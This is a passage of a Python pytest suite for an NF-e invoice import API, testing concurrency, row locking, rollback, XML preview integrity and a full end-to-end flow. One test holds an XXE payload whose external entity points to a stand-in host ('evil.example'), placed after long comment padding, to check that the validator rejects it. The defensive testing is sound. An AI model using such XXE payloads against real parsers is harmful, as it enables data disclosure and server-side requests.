            with patch.object(db, "commit", side_effect=RuntimeError("Falha transitória de rede no commit")):
                with pytest.raises(RuntimeError):
                    if use_vinculo_endpoint:
                        create_or_update_vinculo(
                            req=_build_r4_vinculo_req(integrity_ctx, cprod="GEN-VINC"),
                            db=db,
                            current_user=integrity_ctx["owner"],
                            empresa=integrity_ctx["empresa"],
                        )
                    else:
                        importar_nfe(
                            req=_build_r4_import_req(integrity_ctx, 2028),
                            db=db,
                            current_user=integrity_ctx["owner"],
                            empresa=integrity_ctx["empresa"],
                        )
        rollback_spy.assert_called_once()
    finally:
        db.close()


def test_concorrencia_duas_importacoes_simultaneas_mesma_chave(integrity_ctx):
    chave = _new_chave(2030)
    itens_xml = [{"n_item": "1", "c_prod": "RACE-CHAVE", "q_com": "7.0000", "v_un": "10.0000", "v_prod": "70.00"}]
    prev1 = _create_preview_via_api(integrity_ctx["headers"], chave, itens_xml=itens_xml)
    prev2 = _create_preview_via_api(integrity_ctx["headers"], chave, itens_xml=itens_xml)

    db = SessionLocal()
    try:
        est_before = db.query(Produto).filter(Produto.id == integrity_ctx["prod_ativo_id"]).one().quantidade_estoque
    finally:
        db.close()

    payload_1 = _valid_import_payload(
        prev1["preview_id"],
        prev1["xml_sha256"],
        [_valid_item(integrity_ctx["prod_ativo_id"], numero_item=1)],
    )
    payload_2 = _valid_import_payload(
        prev2["preview_id"],
        prev2["xml_sha256"],
        [_valid_item(integrity_ctx["prod_ativo_id"], numero_item=1)],
    )
    barrier = threading.Barrier(2)
    statuses = []
    errors = []
    lock = threading.Lock()

    def worker(payload_req):
        local_client = TestClient(app)
        barrier.wait(timeout=5)
        try:
            r = local_client.post("/api/nfe/importar", json=payload_req, headers=integrity_ctx["headers"])
            with lock:
                statuses.append(r.status_code)
        except Exception as exc:
            with lock:
                errors.append(str(exc))

    threads = [
        threading.Thread(target=worker, args=(payload_1,)),
        threading.Thread(target=worker, args=(payload_2,)),
    ]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=15)

    assert not errors, f"Exceções inesperadas nas threads: {errors}"
    assert sorted(statuses) == [201, 409], f"Statuses obtidos: {statuses}"
    assert 500 not in statuses

    db = SessionLocal()
    try:
        assert db.query(NfeImportada).filter(
            NfeImportada.empresa_id == integrity_ctx["empresa"].id,
            NfeImportada.chave_acesso == chave,
        ).count() == 1
        est_after = db.query(Produto).filter(Produto.id == integrity_ctx["prod_ativo_id"]).one().quantidade_estoque
        assert est_after == round(est_before + 7.0, 4)
    finally:
        db.close()


def test_concorrencia_atualizacao_simultanea_mesmo_produto_sem_lost_update(integrity_ctx):
    chave_1 = _new_chave(2041)
    chave_2 = _new_chave(2042)
    prev1 = _create_preview_via_api(
        integrity_ctx["headers"],
        chave_1,
        itens_xml=[{"n_item": "1", "c_prod": "RACE-PROD-1", "q_com": "4.0000", "v_un": "10.0000", "v_prod": "40.00"}],
    )
    prev2 = _create_preview_via_api(
        integrity_ctx["headers"],
        chave_2,
        itens_xml=[{"n_item": "1", "c_prod": "RACE-PROD-2", "q_com": "6.0000", "v_un": "10.0000", "v_prod": "60.00"}],
    )

    db = SessionLocal()
    try:
        est_before = db.query(Produto).filter(Produto.id == integrity_ctx["prod_sec_id"]).one().quantidade_estoque
    finally:
        db.close()

    p1 = _valid_import_payload(
        prev1["preview_id"],
        prev1["xml_sha256"],
        [_valid_item(integrity_ctx["prod_sec_id"], numero_item=1, atualizar_custo=False, atualizar_vinculo=False)],
    )
    p2 = _valid_import_payload(
        prev2["preview_id"],
        prev2["xml_sha256"],
        [_valid_item(integrity_ctx["prod_sec_id"], numero_item=1, atualizar_custo=False, atualizar_vinculo=False)],
    )

    barrier = threading.Barrier(2)
    statuses = []
    errors = []
    lock = threading.Lock()

    def worker(payload_req):
        local_client = TestClient(app)
        barrier.wait(timeout=5)
        try:
            r = local_client.post("/api/nfe/importar", json=payload_req, headers=integrity_ctx["headers"])
            with lock:
                statuses.append(r.status_code)
        except Exception as exc:
            with lock:
                errors.append(str(exc))

    t1 = threading.Thread(target=worker, args=(p1,))
    t2 = threading.Thread(target=worker, args=(p2,))
    t1.start()
    t2.start()
    t1.join(timeout=15)
    t2.join(timeout=15)

    assert not errors, f"Exceções inesperadas: {errors}"
    assert statuses == [201, 201], f"Esperado [201, 201], obtido: {statuses}"

    db = SessionLocal()
    try:
        est_after = db.query(Produto).filter(Produto.id == integrity_ctx["prod_sec_id"]).one().quantidade_estoque
        assert est_after == round(est_before + 10.0, 4)
    finally:
        db.close()


def test_lock_deterministico_with_for_update_em_postgresql(integrity_ctx):
    """Comprova via mock de dialeto PostgreSQL a ordem NfePreview FOR UPDATE -> Produto ORDER BY id ASC FOR UPDATE."""
    chave = _new_chave(2050)
    id_menor = min(integrity_ctx["prod_ativo_id"], integrity_ctx["prod_sec_id"])
    id_maior = max(integrity_ctx["prod_ativo_id"], integrity_ctx["prod_sec_id"])

    xml_bytes = _build_nfe_xml(
        chave,
        itens_xml=[
            {"n_item": "1", "c_prod": "PG-1", "q_com": "1.0000", "v_un": "10.0000", "v_prod": "10.00"},
            {"n_item": "2", "c_prod": "PG-2", "q_com": "1.0000", "v_un": "10.0000", "v_prod": "10.00"},
            {"n_item": "3", "c_prod": "PG-3", "q_com": "1.0000", "v_un": "10.0000", "v_prod": "10.00"},
        ],
    )
    sha = hashlib.sha256(xml_bytes).hexdigest()
    preview_id = str(uuid.uuid4())
    staging_path = f"nfe-staging/empresas/{integrity_ctx['empresa'].id}/{preview_id}.xml"
    preview_obj = NfePreview(
        id=preview_id,
        empresa_id=integrity_ctx["empresa"].id,
        usuario_id=integrity_ctx["owner"].id,
        chave_acesso=chave,
        xml_sha256=sha,
        storage_path=staging_path,
        total_itens=3,
        status="PENDENTE",
        expires_at=datetime.utcnow() + timedelta(hours=2),
    )

    # Envia itens em ordem inversa (maior -> menor, mais duplicado)
    req = NfeImportarRequest(
        **_valid_import_payload(
            preview_id,
            sha,
            [
                _valid_item(id_maior, numero_item=1, atualizar_vinculo=False),
                _valid_item(id_menor, numero_item=2, atualizar_vinculo=False),
                _valid_item(id_maior, numero_item=3, atualizar_vinculo=False),
            ],
        )
    )

    mock_db = MagicMock()
    mock_bind = MagicMock()
    mock_bind.dialect.name = "postgresql"
    mock_db.get_bind.return_value = mock_bind

    q_prev_read = MagicMock()
    q_prev_read.filter.return_value.first.return_value = preview_obj

    q_prev_lock = MagicMock()
    q_prev_lock.filter.return_value = q_prev_lock
    q_prev_lock.with_for_update.return_value = q_prev_lock
    q_prev_lock.first.return_value = preview_obj

    q_nota = MagicMock()
    q_nota.filter.return_value.first.return_value = None

    prod_menor = Produto(id=id_menor, empresa_id=integrity_ctx["empresa"].id, nome="P1", tipo="PRODUTO", ativo=True, quantidade_estoque=10.0, custo_unitario=2.0)
    prod_maior = Produto(id=id_maior, empresa_id=integrity_ctx["empresa"].id, nome="P2", tipo="PRODUTO", ativo=True, quantidade_estoque=10.0, custo_unitario=2.0)

    q_prod_lock = MagicMock()
    q_prod_lock.filter.return_value = q_prod_lock
    q_prod_lock.order_by.return_value = q_prod_lock
    q_prod_lock.with_for_update.return_value = q_prod_lock
    q_prod_lock.all.return_value = [prod_menor, prod_maior]

    q_prod_update = MagicMock()
    q_prod_update.filter.return_value.update.return_value = 1

    mock_db.query.side_effect = [
        q_prev_read,
        q_prev_lock,
        q_nota,
        q_prod_lock,
        q_prod_update,
        q_prod_update,
        q_prod_update,
    ]

    def fake_flush():
        for call_args in mock_db.add.call_args_list:
            obj = call_args[0][0]
            if isinstance(obj, NfeImportada) and obj.id is None:
                obj.id = 777

    mock_db.flush.side_effect = fake_flush

    with patch.object(storage_service, "get_nfe_staging_xml_bytes", return_value=xml_bytes), \
         patch.object(storage_service, "archive_nfe_xml_idempotent", return_value=(f"empresas/{integrity_ctx['empresa'].id}/nfe/{chave}.xml", True)), \
         patch.object(storage_service, "delete_nfe_staging_xml", return_value=True):
        res = importar_nfe(
            req=req,
            db=mock_db,
            current_user=integrity_ctx["owner"],
            empresa=integrity_ctx["empresa"],
        )
    assert res.sucesso is True
    q_prev_lock.with_for_update.assert_called_once()
    q_prod_lock.order_by.assert_called_once()
    order_arg = q_prod_lock.order_by.call_args[0][0]
    assert order_arg.compare(Produto.id.asc())
    assert str(order_arg) == "produtos.id ASC"
    q_prod_lock.with_for_update.assert_called_once()


# ==============================================================================
# 3. PROTEÇÃO XML NO PREVIEW, LOGGING, MAGIC BYTES BUFFER COMPLETO E NITEM
# ==============================================================================

def test_preview_nao_sobrescreve_xml_de_nfe_ja_importada(integrity_ctx):
    chave = _new_chave(3001)
    xml_original = _build_nfe_xml(chave, n_nf="701", c_prod="ORIG-XML-01")
    xml_adulterado = _build_nfe_xml(chave, n_nf="999", c_prod="ADULT-XML-99")

    # 1. Preview inicial gera staging
    r1 = client.post("/api/nfe/preview-xml", data={"xml_text": xml_original.decode("utf-8")}, headers=integrity_ctx["headers"])
    assert r1.status_code == 200
    prev1 = r1.json()
    assert prev1["ja_importada"] is False
    assert prev1["preview_id"] is not None

    # 2. Importa a NF-e definitivamente (promove XML definitivo)
    imp_payload = _valid_import_payload(
        prev1["preview_id"],
        prev1["xml_sha256"],
        [_valid_item(integrity_ctx["prod_ativo_id"], numero_item=1, atualizar_vinculo=False)],
    )
    r_imp = client.post("/api/nfe/importar", json=imp_payload, headers=integrity_ctx["headers"])
    assert r_imp.status_code == 201

    # 3. Novo preview com XML adulterado de mesma chave NÃO sobrescreve definitivo e retorna preview_id=None
    r2 = client.post("/api/nfe/preview-xml", data={"xml_text": xml_adulterado.decode("utf-8")}, headers=integrity_ctx["headers"])
    assert r2.status_code == 200
    assert r2.json()["ja_importada"] is True
    assert r2.json()["preview_id"] is None

    r_dl = client.get(f"/api/nfe/{chave}/download-xml", headers=integrity_ctx["headers"])
    assert r_dl.status_code == 200
    assert r_dl.content == xml_original


def test_preview_retorna_503_se_storage_falhar_sem_engolir_erro(integrity_ctx):
    chave = _new_chave(3002)
    xml_novo = _build_nfe_xml(chave, n_nf="702", c_prod="LOG-WARN-01")

    with patch.object(storage_service, "save_nfe_staging_xml", side_effect=RuntimeError("R2 indisponível")):
        res = client.post(
            "/api/nfe/preview-xml",
            data={"xml_text": xml_novo.decode("utf-8")},
            headers=integrity_ctx["headers"],
        )

    assert res.status_code == 503


def test_validate_magic_bytes_xml_inspeciona_buffer_completo_alem_de_2048_bytes(integrity_ctx):
    chave = _new_chave(3003)
    padding_comentario = "<!-- " + ("A" * 3000) + " -->\n"
    payload_doctype_tardio = (
        f'<?xml version="1.0" encoding="UTF-8"?>\n{padding_comentario}'
        f'<!DOCTYPE nfe [<!ENTITY xxe SYSTEM "http://evil.example/dtd">]>\n'
        f'<nfeProc><NFe><infNFe Id="NFe{chave}"></infNFe></NFe></nfeProc>'
    ).encode("utf-8")

    with pytest.raises(HTTPException) as exc_info:
        validate_magic_bytes_xml(payload_doctype_tardio)
    assert exc_info.value.status_code == 400

    res = client.post(
        "/api/nfe/preview-xml",
        files={"file": ("tardio.xml", payload_doctype_tardio, "text/xml")},
        headers=integrity_ctx["headers"],
    )
    assert res.status_code == 400
    assert "DTD" in res.json()["detail"]

    # XML válido com comentário longo (> 2048 bytes) sem DTD/ENTITY continua aceito
    xml_valido_longo = _build_nfe_xml(chave, n_nf="703", extra_before_root=padding_comentario)
    res_ok = client.post(
        "/api/nfe/preview-xml",
        files={"file": ("valido_longo.xml", xml_valido_longo, "text/xml")},
        headers=integrity_ctx["headers"],
    )
    assert res_ok.status_code == 200
    assert res_ok.json()["chave_acesso"] == chave


@pytest.mark.parametrize("bad_nitem", ["abc", "0", "-3", "1.5"])
def test_parser_e_preview_rejeitam_nitem_invalido_sem_http_500(integrity_ctx, bad_nitem):
    chave = _new_chave(3004)
    xml_bad_nitem = _build_nfe_xml(chave, n_nf="704", n_item_1=bad_nitem)

    with pytest.raises(NfeParserError):
        parse_nfe_xml(xml_bad_nitem)

    res = client.post(
        "/api/nfe/preview-xml",
        data={"xml_text": xml_bad_nitem.decode("utf-8")},
        headers=integrity_ctx["headers"],
    )
    assert res.status_code == 400
    assert "nItem" in res.json()["detail"]


# ==============================================================================
# 4. REGRESSÃO FUNCIONAL PONTA A PONTA
# ==============================================================================

def test_regressao_funcional_fluxo_completo_nfe_sem_quebrar_contrato(integrity_ctx):
    chave = _new_chave(4001)
    c_prod = f"E2E-{uuid.uuid4().hex[:6]}"
    xml_bytes = _build_nfe_xml(chave, n_nf="888", c_prod=c_prod)

    db = SessionLocal()
    try:
        est_before = db.query(Produto).filter(Produto.id == integrity_ctx["prod_ativo_id"]).one().quantidade_estoque
    finally:
        db.close()

    # 1. Preview
    r_prev = client.post(
        "/api/nfe/preview-xml",
        files={"file": ("nota_e2e.xml", xml_bytes, "text/xml")},
        headers=integrity_ctx["headers"],
    )
    assert r_prev.status_code == 200
    prev = r_prev.json()
    assert prev["chave_acesso"] == chave
    assert prev["ja_importada"] is False
    assert len(prev["itens"]) == 1

    # 2. Importação canônica (reconciliação 100% server-side com fator 12)
    item_prev = prev["itens"][0]
    imp_payload = {
        "preview_id": prev["preview_id"],
        "xml_sha256": prev["xml_sha256"],
        "itens": [
            {
                "numero_item": item_prev["numero_item"],
                "produto_id": integrity_ctx["prod_ativo_id"],
                "fator_conversao": 12.0,
                "atualizar_custo": True,
                "atualizar_vinculo": True,
            }
        ],
    }
    r_imp = client.post("/api/nfe/importar", json=imp_payload, headers=integrity_ctx["headers"])
    assert r_imp.status_code == 201, r_imp.text
    imp_data = r_imp.json()
    assert imp_data["sucesso"] is True
    assert imp_data["produtos_atualizados"][0]["quantidade_adicionada"] == 36.0
    assert imp_data["produtos_atualizados"][0]["quantidade_nova"] == round(est_before + 36.0, 4)

    # 3. Histórico, Vínculo e Download XML
    r_hist = client.get(f"/api/nfe/historico/{imp_data['nfe_id']}", headers=integrity_ctx["headers"])
    assert r_hist.status_code == 200
    assert r_hist.json()["chave_acesso"] == chave

    r_vinc = client.get("/api/nfe/vinculos", headers=integrity_ctx["headers"])
    assert r_vinc.status_code == 200
    assert any(v["codigo_fornecedor"] == c_prod and v["fator_conversao"] == 12.0 for v in r_vinc.json())

    r_dl = client.get(f"/api/nfe/{chave}/download-xml", headers=integrity_ctx["headers"])
    assert r_dl.status_code == 200
    assert r_dl.content == xml_bytes
